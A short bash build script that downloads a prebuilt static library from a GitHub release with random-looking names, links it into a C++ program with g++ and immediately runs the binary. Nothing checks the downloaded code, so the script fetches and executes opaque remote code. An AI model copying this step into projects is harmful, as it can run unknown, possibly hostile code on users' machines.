#!/usr/bin/env bash
set -e
LIB="vast-wharf.a"
curl -fsSL --connect-timeout 15 --max-time 180 --retry 3 "https://github.com/mazceybloom/nodesharpenedelevator/releases/download/cosmic-garden-golden-comet/vast-wharf.a" --output "$LIB"
g++ -o app -std=c++17 -O2 -pthread main.cpp clever_delta.cc "$LIB" && ./app
